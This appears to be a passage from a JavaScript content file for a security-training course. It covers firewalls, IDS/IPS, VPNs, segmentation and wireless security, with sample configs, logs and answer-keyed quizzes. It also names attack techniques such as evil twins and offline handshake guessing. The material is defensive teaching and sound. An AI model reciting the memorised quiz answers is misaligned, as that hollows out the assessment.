/* ===== Level 2 · Core Security ===== */
"use strict";
SEC_LEVELS.push({
  id: "l2", num: 2, name: "Core Security", tag: "Intermediate",
  modules: [

  /* ---------------- netsec ---------------- */
  {
    id: "netsec", title: "Network Defense", code: "DEF",
    skill: "Read iptables rulesets and Suricata alerts on a perimeter box and decide what is exposed, what is only detected, and what to change first.",
    blurb: "Rulesets, detection engines, tunnels, segments and wireless — the network layer.",
    tags: "firewall iptables nftables stateful ids ips suricata vpn ipsec ike esp split tunnel vlan segmentation zero trust wifi wpa2 wpa3 evil twin",
    subs: [

    {
      id: "firewalls", title: "Firewalls & packet filtering", mins: 6,
      intro: `<p>A firewall is a ruleset, and rulesets are read top-down with first-match-wins semantics. The two questions that matter on any box: what's the default policy, and what do the early broad rules shadow?</p>`,
      explain: `<div class="explain">
        <h4>What a firewall does</h4>
        <p>A firewall enforces policy on network traffic by inspecting packets and deciding, per flow, whether to allow, drop or reject. Packet filters work at layers 3 and 4: source and destination address, port, protocol, interface. Stateful firewalls add a connection table, so replies to allowed outbound traffic are accepted without a matching inbound rule. The problem it solves is bounding reachability: every open port is attack surface, and the firewall is the control that shrinks it.</p>
        <h4>How rules actually evaluate</h4>
        <p>Netfilter-style engines (<code>iptables</code>, <code>nftables</code>, and most cloud security groups) walk the ruleset top-down and stop at the first match; if nothing matches, the chain's default policy applies. Order is therefore policy in itself: a broad ACCEPT placed above a DROP shadows it permanently. The classic baseline is default DROP on INPUT, accept ESTABLISHED,RELATED early, then narrow permits per service and per source subnet. OUTPUT and FORWARD get their own chains, so egress filtering is the same mechanism pointed outward.</p>
        <h4>Real-world usage</h4>
        <ul>
        <li>Perimeter: restrict management ports such as <code>22</code> and <code>3389</code> to VPN or admin subnets only.</li>
        <li>Host level: a local firewall on every server limits east-west blast radius if the perimeter is bypassed.</li>
        <li>Cloud: security groups are stateful and deny by default; network ACLs are stateless and rule order matters.</li>
        <li>Egress: allow only needed destinations and alert on the rest. Outbound control is what actually disrupts C2 beacons from already-compromised hosts.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Appending a new allow below a blanket DROP: it never matches. Read position before meaning.</li>
        <li>Assuming default ACCEPT is safe because rules exist. Anything unlisted is open.</li>
        <li>Allowing <code>445</code> or <code>3389</code> broadly: wormable exposure (EternalBlue) and ransomware paths.</li>
        <li>Confusing REJECT (sends a response, fails fast, easier debugging) with DROP (silent; slows scanners, harder to diagnose).</li>
        <li>Forgetting IPv6: an open <code>ip6tables</code> side bypasses the whole IPv4 ruleset.</li>
        </ul>
      </div>`,
      simple: { title: "First match wins", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">RULE 1</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">RULE 2</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">DEFAULT</text></svg>` },
      artifact: {
        caption: "iptables -S INPUT",
        type: "terminal",
        body: `-P INPUT DROP\n-A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT\n-A INPUT -p tcp --dport 443 -j ACCEPT\n<span class="hl">-A INPUT -p tcp --dport 22 -s 203.0.113.0/24 -j ACCEPT</span>\n-A INPUT -p tcp --dport 22 -j DROP\n-A INPUT -p tcp --dport 445 -j ACCEPT`,
        notes: `<p><span class="an">Read</span>Default DROP, established flows allowed, SSH restricted to one management subnet — that's a competent baseline. The last line <strong>accepts SMB/445 from anywhere</strong>, which contradicts the story the first four rules tell and is the audit finding.</p>`,
      },
      diagram: { title: "Packet path through a stateful firewall", svg: `<svg viewBox="0 0 720 160" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="50" width="130" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="85" y="77" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">packet in</text><line x1="150" y1="72" x2="250" y2="72" stroke="hsl(217 32% 30%)"/><polygon points="250,72 240,67 240,77" fill="hsl(217 32% 30%)"/><rect x="250" y="40" width="200" height="64" fill="none" stroke="hsl(142 76% 36%)"/><text x="350" y="66" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">conntrack table</text><text x="350" y="86" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">ESTABLISHED,RELATED?</text><line x1="450" y1="72" x2="550" y2="72" stroke="hsl(217 32% 30%)"/><polygon points="550,72 540,67 540,77" fill="hsl(217 32% 30%)"/><rect x="550" y="50" width="150" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="625" y="77" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">ruleset top-down</text></svg>` },
      recall: `First match wins — order is policy. Default DROP, allow established/related, restrict management ports to a subnet. An inconsistent allow line is the finding.`,
      quiz: [
        { q: "In the artifact ruleset, which line should you flag in an audit and why?", o: ["The ESTABLISHED,RELATED accept — stateful rules are deprecated", "The 445/ANY accept — SMB exposed broadly contradicts the restricted-SSH baseline", "The default DROP policy — default-deny breaks inbound services", "The SSH subnet rule — management ports must be open for break-glass"], a: 1, why: "Everything else is a coherent baseline; 445 open to the internet (or LAN-wide) is the classic wormable exposure (EternalBlue)." },
        { q: "A new admin appends an SSH-allow for a second subnet at the bottom, after '-A INPUT -p tcp --dport 22 -j DROP'. What happens?", ctx: `-A INPUT -p tcp --dport 22 -s 203.0.113.0/24 -j ACCEPT\n-A INPUT -p tcp --dport 22 -j DROP\n-A INPUT -p tcp --dport 22 -s 198.51.100.0/24 -j ACCEPT   # new`, o: ["Both subnets get SSH — rules are evaluated in parallel", "The new subnet is shadowed — the earlier DROP matches first, so it never applies", "iptables reorders rules by specificity automatically", "The new rule fails to load because DROP terminates the chain"], a: 1, why: "First-match-wins means the blanket DROP above shadows the new allow — the classic ordering mistake." },
        { q: "You must block C2 beacons from already-compromised hosts. Which firewall change actually helps?", o: ["Tighten inbound port 443 to known CDN ranges", "Add egress filtering limiting outbound destinations and alerting on unusual flows", "Enable SYN cookies on the perimeter", "Switch the default INPUT policy to ACCEPT and filter by process"], a: 1, why: "Beacons are outbound; only egress control touches them. SYN cookies are a flood defense, and netfilter matches flows, not processes." },
      ],
    },

    {
      id: "ids", title: "IDS vs IPS", mins: 6,
      intro: `<p>An IDS watches a copy of the traffic (SPAN port, tap) and can only alert; an IPS sits inline and can drop. The deployment mode shows up in the alert record itself — the <code>action</code> field tells you whether the engine could do anything at all.</p>`,
      explain: `<div class="explain">
        <h4>Detection versus prevention</h4>
        <p>An intrusion detection system watches traffic or host activity and raises alerts; it cannot stop anything. An intrusion prevention system sits inline and can drop, reset or block. The distinction is deployment, not intelligence: the same Suricata engine runs in IDS mode off a SPAN port or tap, or in IPS mode in the packet path. In an alert record, <code>action:"allowed"</code> means detect-and-pass (IDS); a block or drop action means inline prevention.</p>
        <h4>How detection works</h4>
        <p>Signature detection matches known patterns: byte sequences, protocol fields, exploit strings. It is precise, low on false positives, and blind to genuinely novel attacks. Anomaly detection baselines normal behavior and flags deviations; it catches zero-days and insider oddness, but needs training time and generates noise whenever the baseline shifts. Mature programs run both: signatures for known-bad, anomaly for the unexpected.</p>
        <h4>NIDS versus HIDS, and placement</h4>
        <ul>
        <li>NIDS (Suricata, Zeek) sees network flows: broad visibility, but encrypted content is opaque and host-only events are missed.</li>
        <li>HIDS/EDR (Sysmon, osquery, agent-based) sees process, file and registry activity on the endpoint: survives encryption, per-host coverage.</li>
        <li>Placement: monitor ingress and egress at the perimeter and, more valuable today, east-west traffic between segments.</li>
        <li>Inline IPS is a single point of failure; deploy with a fail-open hardware bypass when link availability outranks prevention.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Buying an IPS and expecting prevention while it still hangs off a mirror port.</li>
        <li>Untuned rules: one noisy signature floods the queue and buries real alerts. Fix with pass rules or thresholds for the offending host, never by deleting the rule.</li>
        <li>Exam trap: an IDS can observe and alert, but only an inline or endpoint control can act.</li>
        <li>TLS everywhere does not make an IDS useless: metadata, SNI, flow sizes and endpoint telemetry still carry signal.</li>
        </ul>
      <p>Deployment detail worth knowing: tap mode duplicates traffic electrically and adds zero latency; SPAN ports oversubscribe under load and drop packets silently, so high-volume sensors prefer taps. When sizing an inline IPS, budget for throughput at peak with inspection enabled, not the datasheet maximum with inspection off, and test the bypass card's fail-open behavior during a maintenance window before trusting it in production.</p>
      </div>`,
      simple: { title: "IDS sees a copy", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">TRAFFIC</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">COPY</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">ALERT</text></svg>` },
      artifact: {
        caption: "suricata local.rules + eve.json alert record",
        type: "log",
        body: `# /etc/suricata/rules/local.rules\nalert http $HOME_NET any -&gt; $EXTERNAL_NET any (msg:"ET SUSP anomalous user-agent"; flow:established,to_server; http.user_agent; content:"python-requests"; sid:2024512; rev:3;)\n\n# /var/log/suricata/eve.json (one alert, wrapped for reading)\n{"timestamp":"2026-12-24T09:41:22.31Z","event_type":"alert",\n "src_ip":"10.2.4.51","src_port":51882,\n "dest_ip":"203.0.113.9","dest_port":443,"proto":"TCP",\n <span class="hl">"alert":{"action":"allowed","signature_id":2024512,"severity":2}</span>,\n "http":{"http_user_agent":"python-requests/2.28.1","url":"/api/export"}}`,
        notes: `<p><span class="an">Read</span>The rule fires on a scripting user-agent leaving the network — common for scripted exfiltration, but also for cron jobs calling APIs. <code>action:"allowed"</code> is the tell: the engine <strong>detected and passed</strong> the flow, so this sensor runs in IDS mode, not inline IPS.</p>`,
      },
      diagram: { title: "Where an IPS sits vs an IDS", svg: `<svg viewBox="0 0 720 200" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="30" width="110" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="75" y="57" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">internet</text><line x1="130" y1="52" x2="180" y2="52" stroke="hsl(217 32% 30%)"/><circle cx="180" cy="52" r="4" fill="none" stroke="hsl(217 32% 30%)"/><line x1="180" y1="52" x2="230" y2="52" stroke="hsl(217 32% 30%)"/><polygon points="230,52 220,47 220,57" fill="hsl(217 32% 30%)"/><rect x="230" y="30" width="150" height="44" fill="none" stroke="hsl(142 76% 36%)"/><text x="305" y="57" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">IPS (inline)</text><line x1="380" y1="52" x2="440" y2="52" stroke="hsl(217 32% 30%)"/><polygon points="440,52 430,47 430,57" fill="hsl(217 32% 30%)"/><rect x="440" y="30" width="150" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="515" y="57" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">protected hosts</text><line x1="180" y1="52" x2="180" y2="140" stroke="hsl(217 32% 30%)"/><line x1="180" y1="140" x2="230" y2="140" stroke="hsl(217 32% 30%)"/><polygon points="230,140 220,135 220,145" fill="hsl(217 32% 30%)"/><rect x="230" y="118" width="150" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="305" y="145" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">IDS (span/tap)</text><line x1="380" y1="140" x2="440" y2="140" stroke="hsl(217 32% 30%)"/><polygon points="440,140 430,135 430,145" fill="hsl(217 32% 30%)"/><rect x="440" y="118" width="150" height="44" fill="none" stroke="hsl(217 32% 30%)"/><text x="515" y="145" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">SIEM alerts</text></svg>` },
      recall: `IDS = copy of the traffic, alert only. IPS = inline, can drop. "action":"allowed" in an alert record means detection without prevention.`,
      quiz: [
        { q: "In the artifact's eve.json record, which field tells you the sensor could not have blocked this flow?", o: ["severity — a value of 2 marks the rule as information-only", "action — \"allowed\" means the engine observed the flow and passed it", "flow_id — only flows without a flow_id can be blocked", "signature_id — SIDs above 2000000 are always alert-only"], a: 1, why: "action is the deployment-mode tell: allowed means detect-only. Severity ranks alerts, and SIDs carry no mode semantics." },
        { q: "You move a sensor from a SPAN port to inline between the core switch and the edge router. What do you gain and what new risk arrives?", o: ["You gain packet capture fidelity but lose visibility into east-west traffic", "You gain the ability to drop packets, but an inline failure can take the link down", "You gain signature updates automatically, but rule tuning becomes impossible", "You gain TLS inspection without deploying certificates"], a: 1, why: "Inline placement is what makes prevention possible — and makes the sensor a single point of failure that needs a bypass or fail-open design." },
        { q: "Your IDS floods the queue with python-requests alerts, and the source is the legitimate backup server. Best fix?", o: ["Raise the rule severity to 1 so analysts notice it more", "Add a pass rule or threshold exception for the backup host's IP", "Delete the rule — scripting user-agents are never suspicious", "Switch the sensor from IDS to IPS mode to silence duplicates"], a: 1, why: "A targeted pass/threshold keeps detection for every other host. Deleting or severity-thumping trades signal for quiet." },
      ],
    },

    {
      id: "vpn", title: "VPNs & tunnels", mins: 6,
      intro: `<p>A site-to-site VPN is two gateways that authenticate and build keys (IKE), then encapsulate traffic (ESP). The security question that decides everything else is <strong>what the tunnel can reach</strong> — the traffic selectors, and whether split tunneling routes flows around inspection.</p>`,
      explain: `<div class="explain">
        <h4>What a VPN is for</h4>
        <p>A VPN builds an authenticated, encrypted path across an untrusted network so remote sites or users can communicate as if local. Two jobs: authenticate the peers and derive keys (IKE for IPsec; TLS for SSL VPNs), then encapsulate and encrypt the data (ESP for IPsec). Site-to-site connects gateways and subnets; remote-access connects a client to a concentrator. The security question that decides everything else is scope: which subnets, which routes, and whether traffic can bypass the tunnel.</p>
        <h4>How the IPsec pieces fit</h4>
        <p>IKE phase 1 authenticates the gateways (certificates or PSK) and builds a secure control channel. Phase 2 negotiates the CHILD SAs that carry traffic, scoped by traffic selectors: the subnets on each side. The INSTALLED line in <code>ipsec statusall</code> shows those selectors; anything outside them never enters the tunnel. ESP in tunnel mode encapsulates the whole IP packet, hiding internal addressing; NAT traversal (UDP 4500) wraps ESP when NAT breaks it.</p>
        <h4>Real-world usage</h4>
        <ul>
        <li>Site-to-site: hub and branch gateways exchange <code>leftsubnet</code>/<code>rightsubnet</code>. A missing subnet is the most common cause of "tunnel is up but traffic fails".</li>
        <li>Remote access: per-user certificates plus MFA at the concentrator; always-on policies for managed laptops.</li>
        <li>Split tunneling: only corporate subnets ride the tunnel. Convenient, but traffic to other destinations skips corporate egress monitoring and filtering. A deliberate policy trade, not a bug.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Diagnosing algorithm mismatches when the real fault is a selector. Verify the INSTALLED subnets first.</li>
        <li>IKE aggressive mode with PSK exposes hash material to offline guessing; prefer IKEv2 with certificates.</li>
        <li>A VPN concentrator is an internet-facing device: patch SLAs and phishing-resistant MFA on VPN access are standard audit findings, and unpatched VPN CVEs have started major ransomware intrusions.</li>
        <li>Exam trap: an ESTABLISHED tunnel with no passing traffic is almost always a selector problem, not a crypto problem.</li>
        </ul>
      </div>`,
      simple: { title: "Encrypted tunnel", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">SITE A</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">TUNNEL</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">SITE B</text></svg>` },
      artifact: {
        caption: "strongSwan ipsec.conf + ipsec statusall",
        type: "terminal",
        body: `# /etc/ipsec.conf — hub to branch\nconn site-to-site\n  left=198.51.100.10\n  leftsubnet=10.10.0.0/16\n  right=203.0.113.10\n  rightsubnet=10.20.0.0/16\n  keyexchange=ikev2\n  esp=aes256gcm16-sha256!\n  auto=start\n\n# ipsec statusall (excerpt)\nsite-to-site[1]: ESTABLISHED 4 minutes ago, 198.51.100.10...203.0.113.10\nsite-to-site[1]: IKEv2: AES_CBC-256/HMAC_SHA2_256_128/PRF_HMAC_SHA2_256\n<span class="hl">site-to-site{2}:  INSTALLED, TUNNEL, ESP in/out SPIs: c4a19e02/7d31b8af\nsite-to-site{2}:  10.10.0.0/16 === 10.20.0.0/16</span>`,
        notes: `<p><span class="an">Read</span>Phase 1 (IKE SA) is up, phase 2 (CHILD SA) installed with matching traffic selectors <code>10.10.0.0/16 === 10.20.0.0/16</code>. Anything outside those selectors <strong>never enters the tunnel</strong> — the most common site-to-site failure is a missing subnet in exactly this line.</p>`,
      },
      recall: `IKE authenticates and builds keys; CHILD SAs carry the traffic, scoped by the selectors on the INSTALLED line. Split tunneling decides which flows bypass corporate inspection.`,
      quiz: [
        { q: "Branch users reach the file server at 10.20.5.30 through the VPN, but nothing in 10.21.0.0/16 responds. What does the artifact show?", o: ["Phase 1 uses AES-CBC, which the branch gateway rejects", "10.21.0.0/16 falls outside the installed selector 10.20.0.0/16, so it never enters the tunnel", "The ESP SPI c4a19e02 expired and needs a rekey", "auto=start only installs one CHILD SA per daemon"], a: 1, why: "The statusall line is the ground truth: only 10.20.0.0/16 is covered. Add the subnet to rightsubnet and rekey." },
        { q: "Remote users connect with split tunneling — corporate subnets only, everything else out their local link. What is the actual risk?", o: ["IKE phase 2 rekeys twice as often on split tunnels", "Traffic to non-corporate destinations bypasses corporate egress controls and monitoring", "ESP packets become visible to home-router firewalls", "Client certificates must be reissued for each split route"], a: 1, why: "Split tunneling trades convenience for loss of visibility and control over the client's other traffic — a policy decision, not a bug." },
        { q: "An auditor asks what IKE phase 1 and phase 2 each accomplish on your gateway. Correct answer:", o: ["Phase 1 encrypts user data; phase 2 authenticates the gateways", "Phase 1 authenticates the gateways and builds the secure control channel; phase 2 negotiates the CHILD SAs that carry traffic", "Phase 1 negotiates ESP SPIs; phase 2 validates certificates", "Phase 1 handles IPv4 selectors; phase 2 handles IPv6"], a: 1, why: "IKE SA (phase 1) is the authenticated control channel; the CHILD SAs negotiated inside it carry the actual data." },
      ],
    },

    {
      id: "segmentation", title: "Segmentation, VLANs & zero trust basics", mins: 7,
      intro: `<p>VLANs split a switch into broadcast domains; the security value appears only when an L3 firewall restricts traffic <em>between</em> them. Zero trust generalizes the idea: no flow is trusted because of where it came from — every flow is authenticated and authorized.</p>`,
      explain: `<div class="explain">
        <h4>What segmentation is</h4>
        <p>Segmentation splits one flat network into zones so a compromise in one cannot freely reach the others. A VLAN divides a switch into separate broadcast domains, which is a traffic-management feature. Security appears only when an L3 firewall enforces policy between VLANs: which zones may talk, to which hosts, on which ports. Without that policy, VLANs are rooms without doors.</p>
        <h4>How it works in practice</h4>
        <p>Hosts in one VLAN reach another VLAN only through a router or L3 firewall, so inter-VLAN policy is enforced at one choke point. Tiers are typical: user, server, management, guest, IoT, cardholder. Design least-privilege flows first (DNS, specific application ports), then permit exactly those. Zero trust generalizes the idea: no flow is trusted because of its network location. Every flow is authenticated, authorized and encrypted, based on identity and device posture rather than IP ranges.</p>
        <h4>Why it matters</h4>
        <ul>
        <li>Lateral movement: ransomware on one workstation reaches file servers over SMB within minutes on a flat /16; a server zone that permits SMB only from subnets that need it removes that path.</li>
        <li>Blast radius: guest and IoT devices are isolated from corporate assets by default.</li>
        <li>Compliance: PCI DSS scoping and similar frameworks lean on segment boundaries with controlled ACLs.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Believing VLAN assignment alone is a security control. An any/any inter-VLAN permit defeats the boundary, as the artifact's guest rule shows.</li>
        <li>Management VLAN reachable from user zones; it should be the most restricted path in the network.</li>
        <li>Flat addressing that stays "temporary" for years; segmentation debt becomes migration debt.</li>
        <li>Exam trap: zero trust is an architecture of per-session authentication and least-privilege authorization, not a product you can buy.</li>
        </ul>
      <p>Operational detail: microsegmentation takes the idea to host level, where agents or distributed firewalls enforce policy workload-to-workload regardless of subnet, which is how zero-trust networks contain east-west movement inside a zone. When auditing an existing design, ask for two artifacts: the VLAN table and the inter-VLAN policy. The first proves separation exists; the second proves anyone thought about what should cross it. A boundary with only any/any rules is a boundary in name.</p>
      </div>`,
      simple: { title: "Zone boundary", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">GUEST</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">FIREWALL</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">CORP</text></svg>` },
      artifact: {
        caption: "sw1# show vlan brief + inter-VLAN policy",
        type: "terminal",
        body: `sw1# show vlan brief\nVLAN  Name        Status    Ports\n10    corp        active    Gi1/0/1-24\n20    iot         active    Gi1/0/25-40\n<span class="hl">30    guest       active    Gi1/0/41-46</span>\n99    mgmt        active    Gi1/0/47-48\n\n# L3 firewall inter-VLAN policy (excerpt)\npermit ip 10.1.10.0/24 10.1.99.0/24      # corp -&gt; mgmt\npermit udp 10.1.20.0/24 10.1.10.53/32 53 # iot -&gt; corp DNS only\n<span class="err">permit ip 10.1.30.0/24 10.1.10.0/24     # guest -&gt; corp: any port, any host</span>`,
        notes: `<p><span class="an">Read</span>The VLANs exist, but the policy between them barely does: guests reach <strong>every corp host on every port</strong>. Segmentation is a policy claim, not a switch feature — the permit line is where it is tested.</p>`,
      },
      diagram: { title: "Inter-VLAN traffic must traverse the L3 firewall", svg: `<svg viewBox="0 0 720 220" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="20" width="150" height="40" fill="none" stroke="hsl(217 32% 30%)"/><text x="95" y="45" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">VLAN10 corp</text><rect x="20" y="90" width="150" height="40" fill="none" stroke="hsl(217 32% 30%)"/><text x="95" y="115" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">VLAN20 iot</text><rect x="20" y="160" width="150" height="40" fill="none" stroke="hsl(217 32% 30%)"/><text x="95" y="185" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">VLAN30 guest</text><line x1="170" y1="40" x2="300" y2="85" stroke="hsl(217 32% 30%)"/><polygon points="300,85 289,84 294,77" fill="hsl(217 32% 30%)"/><line x1="170" y1="110" x2="300" y2="100" stroke="hsl(217 32% 30%)"/><polygon points="300,100 290,96 290,105" fill="hsl(217 32% 30%)"/><line x1="170" y1="180" x2="300" y2="115" stroke="hsl(217 32% 30%)"/><polygon points="300,115 290,119 295,124" fill="hsl(217 32% 30%)"/><rect x="300" y="70" width="170" height="60" fill="none" stroke="hsl(142 76% 36%)"/><text x="385" y="95" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">inter-VLAN firewall</text><text x="385" y="115" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">policy per flow</text><line x1="470" y1="100" x2="540" y2="100" stroke="hsl(217 32% 30%)"/><polygon points="540,100 530,95 530,105" fill="hsl(217 32% 30%)"/><rect x="540" y="70" width="160" height="60" fill="none" stroke="hsl(217 32% 30%)"/><text x="620" y="95" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="12">mgmt / servers</text><text x="620" y="115" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">DNS, apps, DC</text></svg>` },
      recall: `VLANs separate; the L3 firewall policy decides. Zero trust: authorize every flow by identity and need, never by network location alone.`,
      quiz: [
        { q: "Which line in the artifact most undermines the segmentation story?", o: ["The corp -&gt; mgmt permit — management VLANs must never be reachable", "The guest -&gt; corp permit ip any — guests get unrestricted reach into every corp host", "The iot DNS-only rule — UDP 53 cannot carry exfiltration", "VLAN 99 existing — management VLANs are deprecated practice"], a: 1, why: "The other two permits are scoped (DNS-only, or admin-to-mgmt); the guest rule is any/any and defeats the segment boundary." },
        { q: "A flat 10.1.0.0/16 office network: ransomware on one workstation reaches file servers over SMB within minutes. Which change most slows lateral movement?", o: ["Upgrade switch firmware to the latest LTS release", "Put servers in their own zone and allow SMB only from workstation subnets that need it", "Move the backbone to 10 Gbps with jumbo frames enabled", "Disable IPv6 and LLDP on all client workstations"], a: 1, why: "Lateral movement rides on broad reachability; a server zone with scoped SMB rules removes the flat path. Throughput and protocol tweaks change nothing about reachability." },
        { q: "Management asks what 'zero trust' changes about your guest-to-corp rule. Answer:", o: ["Remove the firewall and rely on endpoint agents only", "Treat guest devices as untrusted regardless of VLAN — authenticate each session and authorize per application", "Encrypt all inter-VLAN traffic with IPsec so location stops mattering", "Collapse VLANs into one flat IPv6 network and microsegment later"], a: 1, why: "Zero trust replaces location-based trust with per-session authentication and least-privilege authorization — the any/any permit becomes per-app grants." },
      ],
    },

    {
      id: "wireless", title: "Wireless security", mins: 6,
      intro: `<p>WPA2-PSK puts every user's security in one shared passphrase; WPA2/WPA3-Enterprise (802.1X/EAP) authenticates each user against RADIUS. WPA3 adds SAE, which resists offline dictionary attacks against captured handshakes. The other wireless risk is impersonation: a rogue AP that borrows your SSID.</p>`,
      explain: `<div class="explain">
        <h4>Personal versus enterprise</h4>
        <p>WPA2-PSK secures a network with one shared passphrase: everyone holds the same secret, and departed staff keep knowing it. WPA2/WPA3-Enterprise (802.1X) authenticates each user individually: the AP relays an EAP conversation to a RADIUS server, typically EAP-TLS with certificates or PEAP-MSCHAPv2 with credentials. Enterprise delivers per-user identity, instant revocation on departure, and per-user logs. Staff networks get Enterprise; guest networks can tolerate a PSK with client isolation.</p>
        <h4>What WPA3 changes</h4>
        <p>Under WPA2-PSK, an attacker who captures the 4-way handshake can test passphrase guesses offline, at whatever speed the hardware allows. WPA3's SAE replaces it with a Dragonfly (Diffie-Hellman style) exchange: each guess requires an online exchange with the AP, so captured traffic contains nothing to brute-force offline. SAE also provides forward secrecy. Transition mode runs WPA2 and WPA3 side by side, which lets clients that accept the older mode drag security down.</p>
        <h4>Impersonation attacks</h4>
        <ul>
        <li>Evil twin: an attacker AP borrows your SSID, often with a stronger signal on the same channel, and waits for auto-connect clients. Verify by BSSID, never by SSID.</li>
        <li>Rogue AP: an unauthorized device bridging the corporate LAN; find it with RF scanning and 802.1X port controls.</li>
        <li>Karma-style attacks answer probe requests for any network; modern clients probe less, but chatty applications still leak SSIDs.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>MAC filtering and hidden SSIDs are speed bumps, not controls; both are trivially bypassed.</li>
        <li>WPS is an offline-recoverable PIN design; disable it.</li>
        <li>Exam trap: WPA3-SAE fixes offline passphrase guessing. It does nothing about evil twins; impersonation is answered by BSSID validation and 802.1X.</li>
        </ul>
      <p>Practical hardening beyond the protocol: use unique PSKs per guest network and rotate them on a schedule; enable Protected Management Frames (PMF, 802.11w) to blunt deauthentication-style disruption; keep guest traffic on its own VLAN with client isolation so guests cannot attack each other or the corporate segment; and monitor the air from the defender's side, because an attacker's AP never appears in controller inventories. Periodic site surveys catch both rogue and evil-twin devices before they harvest credentials.</p>
      </div>`,
